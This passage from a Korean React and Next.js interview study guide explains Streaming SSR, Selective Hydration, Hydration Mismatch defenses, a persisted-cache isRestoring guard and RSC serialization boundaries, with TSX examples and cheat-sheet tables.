| **렌더링 예외 격리 (`ErrorBoundary`)** | Render Phase·생명주기·생성자에서 일반 `Error`가 `throw`되면 가장 가까운 상위 `ErrorBoundary` 클래스 컴포넌트(`getDerivedStateFromError`, `componentDidCatch`)가 포착해 대체 UI로 격리 | 말단 위젯의 렌더링 예외가 경계 없이 루트까지 전파되어 앱 전체가 언마운트되는 화면 백화(White Screen)가 발생하거나, `onClick`·`setTimeout` 콜백 예외를 `ErrorBoundary`가 잡을 것으로 오해해 미처리 크래시 유발 | 기능·위젯 단위로 `ErrorBoundary`를 배치해 백화를 격리하되, 이벤트 핸들러 및 비동기 콜백 예외는 핸들러 내 `try / catch`로 직접 포착해 에러 상태(알림 또는 다음 렌더 재던지기)로 처리 |
| **Primary·Fallback 비대칭과 최소 노출 게이트** | 재중단된 Primary 트리는 `OffscreenComponent` 안에 상태를 보존하지만, Fallback 트리는 Primary의 모든 Promise가 해결되는 즉시 Commit Phase의 `commitDeletionEffects`에 의해 지체 없이 삭제됨 | 120ms 응답 시 스켈레톤 깜빡임(Skeleton Flash)을 막으려 Fallback 내부에 `setTimeout`을 두어도 Primary 완료 즉시 강제 언마운트되어 무력화되며, Render 중 `Date.now()` 기록이나 매 렌더 새 `Promise` `throw` 시 `<StrictMode>` 오염·SSR 블로킹·무한 대기 발생 | Fallback의 `useLayoutEffect`(SSR 미실행)에서 커밋 시각(`shownAt`)을 기록·초기화하고, Primary 형제 슬롯의 게이트가 남은 `minDurationMs` 동안 동일 `until` 목표 시각에 캐시된 타이머 `Promise`를 `throw`하며 `clearTimeout`으로 정리 |

> **면접 꼬리질문 1문장 방어선**
> * **Q. 하나의 `<Suspense>` 안에 형제 컴포넌트 두 개를 나란히 배치했는데도 왜 API 요청이 직렬(Request Waterfall)로 실행될 수 있나요?**
>   **A.** 각 컴포넌트가 자신의 Render Phase 본문에서 네트워크 요청을 시작해 즉시 `Promise`를 `throw`하면 첫 번째 컴포넌트가 던진 순간 상위 `Suspense`로 제어가 넘어가 두 번째 컴포넌트는 호출조차 되지 못하므로, 요청 자체는 렌더링 이전 진입점에서 병렬로 먼저 출발시켜야 합니다.
> * **Q. `ErrorBoundary`로 트리를 감쌌는데도 버튼 `onClick` 핸들러 내부에서 발생한 에러가 포착되지 않는 이유는 무엇인가요?**
>   **A.** `ErrorBoundary`는 Fiber Render Phase와 생명주기·생성자 내부의 동기적 렌더링 예외만 포착하므로, 렌더 루프 밖에서 실행되는 이벤트 핸들러나 `setTimeout` 비동기 콜백의 예외는 직접 `try / catch`로 잡아 상태에 기록해야 합니다.
> * **Q. 스켈레톤 깜빡임을 막기 위해 `fallback` 컴포넌트 내부에 타이머를 두면 왜 최소 노출 시간이 보장되지 않나요?**
>   **A.** Primary 서브트리의 모든 Promise가 해결되는 순간 React가 `commitDeletionEffects`로 Fallback Fiber를 즉시 파괴해 타이머가 무력화되므로, Fallback의 `useLayoutEffect`에서 커밋 시각만 기록하고 실제 지연은 Primary 형제 슬롯의 게이트 컴포넌트가 캐시된 타이머 `Promise`를 `throw`해 경계를 붙잡아야 합니다.

---

## 구획 7. 서버와 클라이언트의 접합: Streaming SSR과 Selective Hydration (`6.1 → 6.2`)

<a id="streaming-ssr-selective-hydration-mismatch"></a>
### `6.1` CSR vs SSR의 한계, Streaming SSR(Selective Hydration), Hydration Mismatch 방어

**인과 도입**
지금까지 다룬 Part 1~5의 모든 코드는 브라우저가 JS 파일 묶음(**번들, Bundle**)을 다운로드해 실행한 뒤 빈 `<div id="root"></div>` 안에 DOM을 그리는 **CSR(Client-Side Rendering)** 방식에서도 돌아갑니다. 하지만 상용 웹 서비스에서 CSR만 쓰면 초기 화면이 늦게 뜨고 검색엔진 수집이 불리해지므로, 서버에서 먼저 HTML을 만들어 내려보내는 **SSR(Server-Side Rendering)**과 이를 클라이언트 React와 접합하는 **Hydration(수화)** 아키텍처가 도입됩니다.

**선행 기저: CSR vs 전통적 SSR과 "Uncanny Valley(불쾌한 골짜기)"**
프론트엔드 경험이 없는 개발자를 위해 브라우저가 웹페이지에 접속했을 때 두 렌더링 방식의 네트워크·실행 타임라인 차이를 먼저 대조합니다.

* **CSR (Client-Side Rendering):** 서버는 텅 빈 HTML 껍데기(`<div id="root"></div>`)와 `<script src="bundle.js">` 링크만 내려보냅니다. 브라우저는 대용량 JS 번들을 다 내려받고 파싱·실행한 뒤에야 비로소 화면을 그리므로, 느린 네트워크에서는 사용자가 수 초 동안 **하얀 빈 화면**만 보게 됩니다.
* **전통적 SSR + 일괄 Hydration:** 서버가 React 컴포넌트를 실행해 완성된 HTML 문자열을 즉시 응답하므로, 브라우저는 JS가 로드되기 전에도 **첫 화면 텍스트와 이미지를 아주 빠르게 표시(빠른 FCP/LCP)**합니다. 이어서 브라우저가 JS 번들을 내려받으면 `hydrateRoot(container, <App/>)`를 실행합니다. **Hydration**이란 서버가 이미 그려 놓은 정적 HTML DOM 노드를 부수고 새로 만드는 대신, 클라이언트에서 Fiber 트리를 구축하며 기존 DOM 노드와 1:1 매칭하고 **이벤트 리스너와 상태(생명력)만 연결하는 과정**입니다.
* **전통적 SSR의 병목 (All-or-Nothing):** 문제는 React 17 이하의 전통적 SSR이 **전체 페이지 단위 일괄 처리**였다는 점입니다. 첫째, 서버에서 느린 API 하나(예: 하단 댓글 DB 조회 3초)가 끝날 때까지 상단 헤더 HTML조차 보낼 수 없었습니다. 둘째, 화면에 버튼이 이미 선명하게 그려져 있는데도 전체 JS 번들이 로드되고 전체 트리 Hydration이 끝날 때까지 아무 버튼도 눌리지 않는 **"Uncanny Valley(보이지만 작동하지 않는 불쾌한 골짜기)"** 구간이 발생했습니다.

**내부 동작과 불변식**
React 18은 축 `5`에서 배운 **`<Suspense>` 경계를 서버 스트리밍과 클라이언트 Hydration의 분할 단위로 재활용**하여 두 병목을 동시에 해결했습니다.

1. **Streaming SSR (`renderToPipeableStream`):**
   서버는 느린 `<CommentsSection/>`을 `<Suspense fallback={<Spinner/>}>`로 감싸 두면 그 데이터를 기다리지 않고 **준비된 페이지 외곽 HTML 셸(헤더·본문)과 스피너 폴백 HTML을 HTTP 청크 스트림으로 먼저 즉시 전송**합니다. 나중에 서버에서 댓글 조회가 완료되면, 같은 연결 스트림을 통해 실제 댓글 HTML 조각과 함께 스피너 자리에 끼워 넣는 짧은 인라인 `<script>`를 추가로 흘려보내 JS 번들 로드 전에도 화면이 완성됩니다.
2. **Selective Hydration (선택적·우선순위 수화):**
   클라이언트의 `hydrateRoot` 역시 전체 트리를 한 번에 동기적으로 묶지 않고 `<Suspense>` 경계 단위로 쪼개어 비동기(Time Slicing) Hydration을 진행합니다. 만약 하단 영역 A를 Hydration하는 도중 사용자가 아직 Hydration되지 않은 **사이드바 영역 B를 클릭**하면, React가 캡처 단계에서 클릭을 감지해 **영역 B의 Hydration 우선순위를 즉시 최상위로 끌어올려 먼저 완료시킨 뒤 방금 클릭 이벤트를 재생(Replay)**해 줍니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
Hydration이 기존 서버 DOM을 파괴하지 않고 재사용하려면 한 가지 절대 불변식이 성립해야 합니다. **"서버가 렌더링한 HTML 트리의 태그 구조·텍스트와 클라이언트의 첫 번째 렌더링(`hydrateRoot`) 결과가 한 글자도 틀리지 않고 정확히 일치해야 한다"**는 것입니다.

만약 컴포넌트 본문에서 다음과 같은 비결정적(Non-deterministic) 값이나 브라우저 전용 분기를 사용하면 즉시 **Hydration Mismatch** 에러가 터집니다.
* `new Date().toLocaleTimeString()` 또는 `Math.random()`: 서버 실행 시각(예: `12:00:01`)과 클라이언트 실행 시각(`12:00:02`)이 달라 텍스트 불일치 발생.
* `typeof window !== 'undefined' ? <MobileMenu/> : <DesktopMenu/>`: 서버에는 `window` 객체가 없으므로 데스크톱 메뉴 HTML을 내려보냈는데, 클라이언트 첫 렌더는 모바일 메뉴를 반환해 태그 구조 불일치 발생.
* 잘못된 HTML 중첩(`<p><div>...</div></p>`): 브라우저 HTML 파서가 자동으로 `<p>`를 닫아 DOM 구조를 변형시키므로 React가 기대한 트리와 어긋남.

Mismatch가 발생하면 React는 경고를 띄우고 서버가 애써 내려준 DOM 서브트리를 폐기한 뒤 클라이언트에서 처음부터 다시 생성하므로 SSR의 성능 이점이 사라지고 포커스·스타일이 깨집니다. 따라서 브라우저 전용 API나 현재 시각은 **서버와 클라이언트의 첫 렌더에서 모두 동일한 플레이스홀더를 반환한 뒤, 클라이언트 마운트 완료 후(`useEffect`) 상태를 갱신하는 2-Pass 렌더링 패턴**으로 방어해야 합니다.

```tsx
import { Suspense, useEffect, useState } from 'react';

// Hydration Mismatch 방어 정석: 서버 렌더와 클라이언트 첫 렌더의 출력을 100% 동일하게 고정
export function LocalClockBadge() {
  const [timeText, setTimeText] = useState<string | null>(null);

  useEffect(() => {
    // useEffect는 서버에서 실행되지 않고 클라이언트 Hydration 완료 직후에만 실행됨
    const update = () => setTimeText(new Date().toLocaleTimeString());
    update();
    const id = window.setInterval(update, 1000);
    return () => window.clearInterval(id);
  }, []);

  // 첫 렌더(Hydration 패스)에서는 서버와 클라이언트가 똑같이 '--:--:--'을 그려 Mismatch 차단
  return <time>{timeText ?? '--:--:--'}</time>;
}

// Streaming SSR & Selective Hydration 경계 설계
export function ArticlePageShell({ articleHtml }: { readonly articleHtml: string }) {
  return (
    <main>
      <header>
        <h1>기술 아티클</h1>
        <LocalClockBadge />
      </header>

      {/* 본문은 서버에서 즉시 스트리밍되어 0초대 표시 */}
      <article>{articleHtml}</article>

      {/* 무거운 추천/댓글 영역은 Suspense로 격리:
          1) 서버 HTML 스트리밍을 막지 않음
          2) 클라이언트에서도 별도 청크로 비동기 Hydration되며 클릭 시 우선 Hydration됨 */}
      <Suspense fallback={<p>댓글을 불러오는 중...</p>}>
        <LazyCommentsList />
      </Suspense>
    </main>
  );
}

function LazyCommentsList() {
  return <section>댓글 목록 영역</section>;
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** Hydration은 서버가 내려준 정적 HTML DOM을 재사용해 Fiber 트리와 이벤트 리스너를 연결하는 과정이며, React 18은 `Suspense` 경계 단위로 HTML을 스트리밍하고 사용자 클릭 영역부터 우선 수화하는 Selective Hydration으로 초기 인터랙션 지연을 해소합니다.
> * **[선택 기준 / 트레이드오프]** 브라우저 전용 값(`localStorage`, `window.innerWidth`, 현재 시각)을 써야 할 때 `useEffect` 2-Pass 렌더링을 쓰면 Mismatch는 효과적으로 막을 수 있지만 마운트 직후 값이 채워지며 작은 UI 전환이 한 번 일어나므로, 고정 크기 스켈레톤 공간을 미리 확보해 CLS를 함께 방어해야 합니다.
> * **[실무·코딩 체크리스트]** 타임스탬프처럼 서버·클라이언트 미세 차이가 불가피한 **단일 말단 텍스트 노드**에 한해서만 React 공식 탈출구인 `<time suppressHydrationWarning>`을 제한적으로 허용하며, 구조적 컴포넌트 분기 불일치를 숨기는 용도로는 절대 쓰지 않습니다.

---

<a id="selective-hydration-and-isrestoring-guard"></a>
### `6.2` Selective Hydration과 비동기 영속 캐시 복원(`isRestoring`) 충돌 가드

**인과 도입**
Part 4(`4.5`)의 **`useSyncExternalStore`**와 방금 다룬 Part 5(`6.1`)의 **`<Suspense>` Selective Hydration**이 실무 데이터 캐시 라이브러리(예: TanStack Query의 `PersistQueryClientProvider`)에서 만날 때, 매우 교묘하고 치명적인 아키텍처 경합 버그가 발생합니다. 서버에서 미리 채워 보낸 데이터(SSR 프리페치)와 브라우저 영속 스토리지(`IndexedDB` / `localStorage`)에서 비동기로 복원되는 클라이언트 캐시가 한 화면에 공존할 때 왜 Hydration Mismatch가 터지고 어떻게 해시 단위로 격리하는지 해부합니다.

**내부 동작과 불변식**
실무 앱에서는 오프라인 지원이나 재방문 속도 향상을 위해 쿼리 캐시(`queryCache` 외부 스토어)를 브라우저 `IndexedDB`에 저장해 두었다가 앱 시작 시 비동기로 복원(Restore)합니다. 이때 복원 프로바이더는 React Context 상태인 `isRestoring: boolean`(초기값 `true` → 복원 완료 후 `false`)을 하위 트리에 내려보냅니다.

문제는 한 페이지 안에 **두 종류의 쿼리가 섞여 있고 `<Suspense>`가 부분 Hydration을 진행 중일 때** 터집니다.
* **유형 A (SSR 프리페치 쿼리):** 서버에서 이미 데이터를 조회해 HTML에 그려 보냈고 초기 캐시에도 `status: 'success'`로 직렬화되어 들어온 쿼리입니다. 초기 Hydration 패스에서 **즉시 데이터를 반환해야 서버 HTML과 일치**합니다.
* **유형 B (클라이언트 전용 복원 쿼리):** 서버에서는 조회하지 않아 서버 HTML에는 `<Suspense>`의 **`fallback` 스켈레톤**이 찍혀 내려왔고, 클라이언트에서 `IndexedDB` 비동기 복원을 통해 `pending` → `success`로 채워지는 쿼리입니다. Hydration이 안전하게 끝날 때까지는 **서버와 똑같이 `pending`(폴백) 상태를 유지**해야 합니다.

여기서 **외부 스토어 직접 변이와 React 상태 커밋 사이의 시간차(Race Gap)**가 발생합니다.
1. 클라이언트 비동기 복원기(Persister)의 Promise가 완료되면서 **외부 스토어인 `queryCache`에 유형 B 데이터를 먼저 직접 써 넣고 구독 알림을 발송**합니다.
2. 프로바이더 컴포넌트의 `setIsRestoring(false)`는 React 스케줄러를 거쳐 다음 렌더 커밋에서야 반영되므로, **아직 React Context 상에서는 `isRestoring === true`인 찰나의 구간**이 생깁니다.
3. 바로 그 순간 아직 Hydration 중이던 `<Suspense>` 서브트리가 렌더링되면서 `useSyncExternalStore`로 `queryCache`를 읽으면, `isRestoring === true`임에도 이미 채워진 유형 B 데이터를 즉시 읽어버려 **서버가 내려보낸 폴백 HTML 대신 완성된 데이터 UI를 그려버리면서 대형 Hydration Mismatch 크래시**를 일으킵니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
이 문제를 단순하게 풀겠다고 "`isRestoring === true`일 때는 무조건 모든 쿼리를 `pending`으로 막자!"라고 전역 차단막을 걸면 반대편 장애가 터집니다. 서버가 이미 완성된 HTML로 내려보낸 **유형 A(SSR 프리페치 쿼리)까지 클라이언트 첫 렌더에서 강제로 `pending` 폴백으로 덮어써져 화면 전체가 깜빡이고 정반대 방향의 Hydration Mismatch**가 발생하기 때문입니다.

따라서 정확한 해결 원리는 **해시 단위 선별 추적(Selective Hash Tracking)**입니다.
1. 클라이언트 복원기가 캐시 복원을 수행할 때, 처음부터 `success`였던 SSR 쿼리는 건드리지 않고 **오직 `pending`(또는 미존재) 상태에서 복원을 통해 새로 완료 상태로 전이시킨 쿼리의 식별자(`queryHash`)들만 별도 `Set`에 기록**합니다.
2. 쿼리 훅(`useBaseQuery` / `QueryObserver`)이 낙관적 스냅샷을 계산할 때, **`isRestoring === true`이면서 동시에 해당 `queryHash`가 방금 클라이언트 복원기가 전이시킨 집합(`restoredFromPendingHashes`)에 속할 때만** 데이터 노출을 보류(`pending` 반환)합니다.
3. 덕분에 유형 A(SSR 데이터)는 막힘없이 즉시 Hydration되고, 유형 B(클라이언트 복원 데이터)는 `isRestoring = false`가 정식 React 커밋을 마친 직후에야 일관되게 화면에 나타납니다.

```tsx
import { useMemo, useSyncExternalStore } from 'react';

export type QueryStatus = 'pending' | 'success';

export interface QueryEntry<T = unknown> {
  readonly queryHash: string;
  readonly status: QueryStatus;
  readonly data: T | undefined;
}

// 외부 쿼리 캐시 스토어 및 비동기 영속 복원기 모델 (TanStack Query 핵심 메커니즘)
export class HydratableQueryCache {
  private entries = new Map<string, QueryEntry>();
  private listeners = new Set<() => void>();
  // 복원 과정에서 'pending/미존재 -> success'로 새로 전이된 쿼리 해시만 선별 기록
  private restoredFromPendingHashes = new Set<string>();

  constructor(ssrDehydratedEntries: readonly QueryEntry[] = []) {
    // SSR에서 프리페치해 내려보낸 쿼리는 초기부터 success 상태로 적재됨 (추적 Set에는 넣지 않음!)
    for (const entry of ssrDehydratedEntries) {
      this.entries.set(entry.queryHash, entry);
    }
  }

  subscribe = (listener: () => void): (() => void) => {
    this.listeners.add(listener);
    return () => this.listeners.delete(listener);
  };

  getEntry<T>(queryHash: string): QueryEntry<T> {
    return (
      (this.entries.get(queryHash) as QueryEntry<T> | undefined) ?? {
        queryHash,
        status: 'pending',
        data: undefined,
      }
    );
  }

  // 비동기 IndexedDB/localStorage 복원기가 데이터를 주입할 때 호출하는 메서드
  hydratePersistedClientEntries(persisted: readonly QueryEntry[]): void {
    let mutated = false;
    for (const incoming of persisted) {
      const existing = this.entries.get(incoming.queryHash);
      // 이미 SSR에서 최신 데이터로 채워진 쿼리는 덮어쓰지 않고 보존
      if (existing?.status === 'success') continue;

      // 클라이언트 복원으로 인해 비로소 pending -> success가 된 해시만 정확히 마킹!
      if (incoming.status === 'success') {
        this.restoredFromPendingHashes.add(incoming.queryHash);
        this.entries.set(incoming.queryHash, incoming);
        mutated = true;
      }
    }
    if (mutated) {
      this.listeners.forEach((l) => l());
    }
  }

  wasRestoredFromPending(queryHash: string): boolean {
    return this.restoredFromPendingHashes.has(queryHash);
  }

  clearRestoredTracking(): void {
    this.restoredFromPendingHashes.clear();
  }
}

// Selective Hydration 환경에서도 Mismatch가 발생하지 않는 안전한 쿼리 소비 Hook
// (주의: TanStack Query의 isRestoring 처리를 설명용으로 단순화한 모델이며, 실제 라이브러리 코드가 아닙니다)
export function useSafeHydratedQuery<T>(
  cache: HydratableQueryCache,
  queryHash: string,
  isRestoring: boolean, // PersistQueryClientProvider Context로부터 전달되는 React 상태
): QueryEntry<T> {
  // pending 폴백 스냅샷 참조를 고정해 Part 4(4.5)의 Object.is 무한 루프 불변식 준수
  const pendingFallback = useMemo<QueryEntry<T>>(
    () => ({ queryHash, status: 'pending', data: undefined }),
    [queryHash],
  );

  const getSnapshot = (): QueryEntry<T> => {
    // [핵심 가드] 외부 스토어(cache)에 이미 데이터가 써졌더라도,
    // 아직 React의 isRestoring=false 커밋 전이며 클라이언트 복원 대상 해시라면 서버와 동일한 pending 유지!
    if (isRestoring && cache.wasRestoredFromPending(queryHash)) {
      return pendingFallback;
    }
    return cache.getEntry<T>(queryHash);
  };

  return useSyncExternalStore(cache.subscribe, getSnapshot, getSnapshot);
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** `<Suspense>` Selective Hydration 도중 비동기 영속 캐시 복원이 React의 `isRestoring = false` 커밋보다 먼저 외부 스토어를 변이시키면 `useSyncExternalStore` 구독자가 복원 데이터를 즉시 읽어 서버 폴백 HTML과 충돌하므로, 복원기가 `pending`에서 새로 전이시킨 쿼리 해시만 선별 기록해 커밋 전까지 노출을 보류해야 합니다.
> * **[선택 기준 / 트레이드오프]** 전역 `isRestoring` 플래그 하나로 모든 쿼리를 일괄 차단하면 SSR 프리페치 데이터까지 폴백으로 밀려 깜빡임이 생기고, 가드 없이 외부 스토어를 즉시 노출하면 부분 Hydration 서브트리가 Mismatch로 폐기되므로 반드시 출처(SSR vs Client Persist)별 해시 분리가 필요합니다.
> * **[실무·코딩 체크리스트]** React 바깥의 외부 스토어(`useSyncExternalStore`)와 React 내부 상태(`Context`/`useState`)를 함께 조합해 초기 렌더링 분기를 결정할 때는 항상 **외부 스토어 동기 알림이 React 상태 커밋보다 한 템포 먼저 도달하는 경합 구간**을 점검해야 합니다.

---

### 구획 7 — 10초 치트시트 & 면접 방어선

| 구분 축 | 핵심 동작 메커니즘 | 프로덕션 장애 시나리오 | 실무 방어 패턴 |
| :--- | :--- | :--- | :--- |
| **Streaming SSR과 Selective Hydration** | `renderToPipeableStream`이 `<Suspense>` 경계 단위로 HTML 셸을 우선 스트리밍한 뒤 완료 조각과 인라인 `<script>`를 후속 전송하고, `hydrateRoot`는 `<Suspense>` 단위로 비동기 수화하며 클릭 영역의 우선순위를 승격해 이벤트를 재생(Replay) | `<Suspense>` 경계 없는 전통적 일괄 SSR에서는 느린 API 하나에 전체 HTML 응답이 막히고, 전체 JS 번들 수화가 끝날 때까지 화면의 버튼이 먹통이 되는 Uncanny Valley 지연 발생 | 페이지 골격과 빠른 콘텐츠를 먼저 내보내고 느린 위젯·댓글 영역은 `<Suspense>` 경계로 격리해 서버 스트리밍과 클라이언트 선택적 수화 단위를 동시에 확보 |
| **Hydration Mismatch와 2-Pass 방어** | `hydrateRoot`가 서버 HTML DOM을 파괴하지 않고 재사용하려면 서버 렌더링 출력과 클라이언트 첫 번째 렌더의 태그 구조·텍스트가 한 글자도 틀리지 않고 일치해야 함 | 본문에서 `new Date().toLocaleTimeString()`, `Math.random()`, `typeof window !== 'undefined'` 분기, 잘못된 HTML 중첩(`<p><div>`)을 쓰면 Mismatch로 서버 DOM이 폐기되고 포커스·스타일이 깨짐 | 브라우저 전용 값과 현재 시각은 첫 렌더 출력을 서버와 동일한 플레이스홀더로 고정한 뒤 마운트 후 `useEffect`에서 갱신하는 2-Pass 패턴(고정 크기 스켈레톤 병행) 적용; `suppressHydrationWarning`은 단일 말단 텍스트에만 제한 사용 |
| **영속 캐시 복원(`isRestoring`) 경합 가드** | `IndexedDB`·`localStorage` 비동기 복원기가 외부 스토어(`queryCache`)를 직접 변이시켜 알림을 보내는 시점과 React Context의 `setIsRestoring(false)` 커밋 시점 사이에 시간차(Race Gap)가 존재 | `isRestoring === true`인 찰나에 부분 Hydration 중인 `<Suspense>`가 `useSyncExternalStore`로 복원 데이터를 읽어 서버 폴백 HTML과 충돌하거나, 전역 차단 시 SSR 프리페치 데이터까지 `pending`으로 덮여 화면 깜빡임 발생 | 복원기가 `pending`·미존재 상태에서 `success`로 새로 전이한 `queryHash`만 별도 `Set`에 기록하고, `isRestoring === true`이면서 해당 `Set`에 속한 쿼리만 고정 참조 `pendingFallback`을 반환해 SSR 쿼리와 출처별 분리 |

> **면접 꼬리질문 1문장 방어선**
> * **Q. Streaming SSR 페이지에서 아직 Hydration이 끝나지 않은 영역을 사용자가 먼저 클릭하면 어떤 일이 일어나나요?**
>   **A.** `hydrateRoot`가 캡처 단계에서 클릭을 감지해 해당 `<Suspense>` 경계의 Hydration 우선순위를 즉시 최상위로 끌어올려 먼저 수화를 완료한 뒤, 방금 발생한 클릭 이벤트를 재생(Replay)하여 인터랙션 지연을 최소화합니다.
> * **Q. 서버·클라이언트 환경 차이를 다룰 때 `typeof window !== 'undefined'` 분기 대신 `useEffect` 2-Pass 렌더링을 써야 하는 이유는 무엇인가요?**
>   **A.** `typeof window !== 'undefined'` 분기는 서버 HTML과 클라이언트 첫 Hydration 렌더 결과를 다르게 만들어 Mismatch와 서버 DOM 폐기를 유발하지만, `useEffect`는 Hydration 완료 이후에만 실행되므로 첫 렌더 출력을 서버와 동일하게 유지해 DOM 재사용 불변식을 지킬 수 있습니다.
> * **Q. 비동기 영속 캐시 복원 중 `isRestoring === true`일 때 모든 쿼리를 일괄 `pending`으로 막으면 왜 다른 문제가 생기나요?**
>   **A.** 서버에서 이미 프리페치해 HTML에 그려 보낸 SSR 쿼리까지 클라이언트 첫 렌더에서 강제로 `pending` 폴백으로 덮어써져 화면 깜빡임과 역방향 Hydration Mismatch가 발생하므로, 복원기가 `pending`에서 새로 채운 쿼리 해시만 선별 추적해 보류해야 합니다.

---

# Part 6. Next.js App Router: RSC 직렬화 경계, 다층 캐시, Server Actions, 웹 보안/SEO (축 7)

## 구획 8. 서버 전용 실행 계층과 풀스택 웹 경계 엔지니어링 (`7.1 → 7.4`)

<a id="ssr-vs-rsc-flight-serialization-boundary"></a>
### `7.1` SSR vs RSC 아키텍처 분리와 Flight 직렬화 경계 · `children` 슬롯 합성

**인과 도입**
Part 5(`6.1`)에서 다룬 Streaming SSR은 첫 화면 HTML 표시 속도를 크게 앞당겼지만, 여전히 치명적인 비용 하나가 남아 있습니다. Hydration을 수행하려면 서버에서 실행했던 컴포넌트 코드와 그 컴포넌트가 `import`한 무거운 마크다운 파서·날짜 포맷터 라이브러리까지 **전부 클라이언트 JS 번들에 똑같이 포함해 브라우저로 전송**해야 한다는 점입니다. 상태(`useState`)도 없고 클릭 이벤트도 없는 순수 조회용 UI까지 브라우저가 다시 다운로드해 실행하는 낭비를 없애기 위해, 아예 서버에서만 실행되고 클라이언트 번들 크기가 `0KB`인 **RSC(React Server Components)** 계층이 도입되었습니다.

**선행 기저: 클라이언트 번들 그래프와 SSR vs RSC의 역할 차이**
백엔드 중심의 TypeScript 개발자가 Next.js App Router를 다룰 때 가장 먼저 구분해야 할 개념은 **SSR과 RSC는 대체 관계가 아니라 상호 보완하는 두 개의 다른 층위**라는 사실입니다.

| 구분 | RSC (Server Component, 기본값) | Client Component (`"use client"` 선언) |
| :--- | :--- | :--- |
| **실행 위치** | **오직 서버에서만 실행** (빌드 타임 또는 요청 시점) | 서버에서 초기 HTML 생성(SSR) **+ 브라우저에서 Hydration 및 리렌더 실행** |
| **클라이언트 번들 포함** | **`0 bytes` (전송되지 않음)** — DB 드라이버·서버 비밀 키 직접 접근 안전 | 파일 자신과 하위 `import` 모듈 전체가 브라우저 다운로드 번들에 포함됨 |
| **비동기 / React API** | `async function Page()`로 직접 `await db.query()` 가능 (`useState`/`useEffect` 사용 불가) | `useState`, `useEffect`, 브라우저 DOM·이벤트 핸들러(`onClick`) 사용 가능 |

**내부 동작과 불변식**
서버와 클라이언트로 나뉜 두 컴포넌트 트리가 하나의 화면으로 합쳐지는 원리는 **RSC Flight 프로토콜**과 **`"use client"` 모듈 경계 규칙**으로 결정됩니다.

1. **Flight 페이로드 직렬화 제약:**
   서버에서 실행을 마친 Server Component 트리는 완성된 HTML 문자열만 만드는 것이 아니라, 클라이언트 React 트리가 받아서 재조정(Reconcile)할 수 있는 네트워크 스트림 포맷인 **Flight 페이로드(특수 구조화된 JSON 유사 텍스트 청크)**로 직렬화되어 전송됩니다.
   따라서 Server Component가 `"use client"` 경계 너머의 Client Component에게 전달하는 모든 `props`는 반드시 **네트워크 너머로 직렬화(Serialization) 가능한 타입**이어야 합니다.
   * **전달 허용:** 문자열·숫자·불리언 등 원시값, 평면 객체(Plain Object)·배열, 이미 평가된 JSX 엘리먼트(`ReactNode`), `"use server"` Server Action 참조.
   * **전달 불가 (런타임 직렬화 에러):** 일반 함수(`onClick={() => ...}` 클로저 인스턴스), 커스텀 클래스 인스턴스(`Date` 외 도메인 클래스, `Map`, `Set`, DB 커넥션 `DatabaseSync` 등), `Symbol`.

2. **`"use client"` 번들 전염성과 `children` 슬롯 격리:**
   파일 최상단에 `"use client"` 지시어를 적는 순간, 번들러는 그 파일이 **`import` 문으로 직접 불러오는 모든 하위 파일들을 자동으로 클라이언트 번들 그래프에 편입**시킵니다. 즉, Client Component 파일 안에서 `import { ServerComments } from './server-comments'`를 호출해 렌더링하려 들면 `ServerComments`까지 클라이언트 코드로 끌려 내려와 DB 조회 코드가 에러를 일으킵니다.
   반면 Part 1(`1.2`)과 Part 4(`4.3`)에서 정립한 **`children` 슬롯 합성 패턴**을 쓰면 이 제약을 완벽하게 돌파할 수 있습니다. 부모 Server Component에서 `<ServerComments/>`를 먼저 실행해 평가된 결과물(Flight 청크)을 만든 뒤 `<ClientModalShell>{children}</ClientModalShell>`의 `children` prop으로 주입하면, `ClientModalShell`은 `ServerComments`를 직접 `import`하지 않고 **어디에 배치할지 구멍(Slot)만 감싸므로** 클라이언트 상태를 유지하면서도 서버 전용 의존성을 클라이언트 번들에서 100% 격리할 수 있습니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
실무에서 양극단의 경계 설계 실수가 모두 장애로 이어집니다.
* **최상단 `"use client"` 오용:** 모달 열림 상태(`useState`) 하나가 필요하다는 이유로 라우트 진입점인 `page.tsx` 최상단에 `"use client"`를 붙여버리면, 페이지 전체가 클라이언트 번들로 전락해 DB 직접 조회와 환경변수 비밀 키 격리가 무너지고 초기 JS 다운로드 용량이 폭증합니다.
* **말단 직렬화 JSON 중복 폭증:** 반대로 천 개의 행을 가진 테이블에서 각 행마다 Client Component로 쪼개고 거대한 중첩 데이터 객체 전체를 `props`로 넘기면, 초기 SSR HTML에 이미 찍힌 텍스트가 **Flight 직렬화 페이로드 안에 또 한 번 중복 기록되어** 네트워크 응답 크기가 2배로 부풀어 오릅니다. 따라서 목록·표·본문 마크업은 서버에서 렌더링하고, 상호작용이 필요한 폼·토글 버튼 말단에만 최소한의 원시 식별자(`postId: number`)를 넘겨 `"use client"` 아일랜드로 분리해야 합니다.

```tsx
// 1. client-modal-shell.tsx — 말단 상호작용 상태만 담당하는 Client Component
'use client';

import { useState, type ReactNode } from 'react';

export interface ClientModalShellProps {
  readonly postId: number;       // 직렬화 가능한 원시값만 prop으로 수신
  readonly children: ReactNode;  // 서버에서 이미 평가된 Flight 서브트리 슬롯
}

export function ClientModalShell({ postId, children }: ClientModalShellProps) {
  const [isOpen, setIsOpen] = useState(false);

  return (
    <section>
      <button type="button" onClick={() => setIsOpen(true)}>
        게시글 #{postId} 댓글 열기
      </button>

      {isOpen && (
        <div role="dialog" aria-modal="true">
          <button type="button" onClick={() => setIsOpen(false)}>닫기</button>
          {/* ServerComments의 코드나 DB 라이브러리를 번들에 전혀 포함하지 않은 채 결과만 렌더링 */}
          <div>{children}</div>
        </div>
      )}
    </section>
  );
}
```

```tsx
// 2. app/posts/[id]/page.tsx — DB에 직접 접근하고 구조를 조립하는 Server Component
import { ClientModalShell } from './client-modal-shell';

interface CommentRow {
  readonly id: number;
  readonly authorName: string;
  readonly content: string;
}

// 서버 전용 컴포넌트: async/await로 DB를 직접 조회하며 클라이언트 번들 크기 0KB
async function ServerComments({ postId }: { readonly postId: number }) {
  const comments: readonly CommentRow[] = await queryCommentsFromDb(postId);
  return (
    <ul>
      {comments.map((c) => (
        <li key={c.id}>
          <strong>{c.authorName}:</strong> {c.content}
        </li>
      ))}
    </ul>
  );
}

export default async function PostDetailPage({
  params,
}: {
  readonly params: Promise<{ id: string }>;
}) {
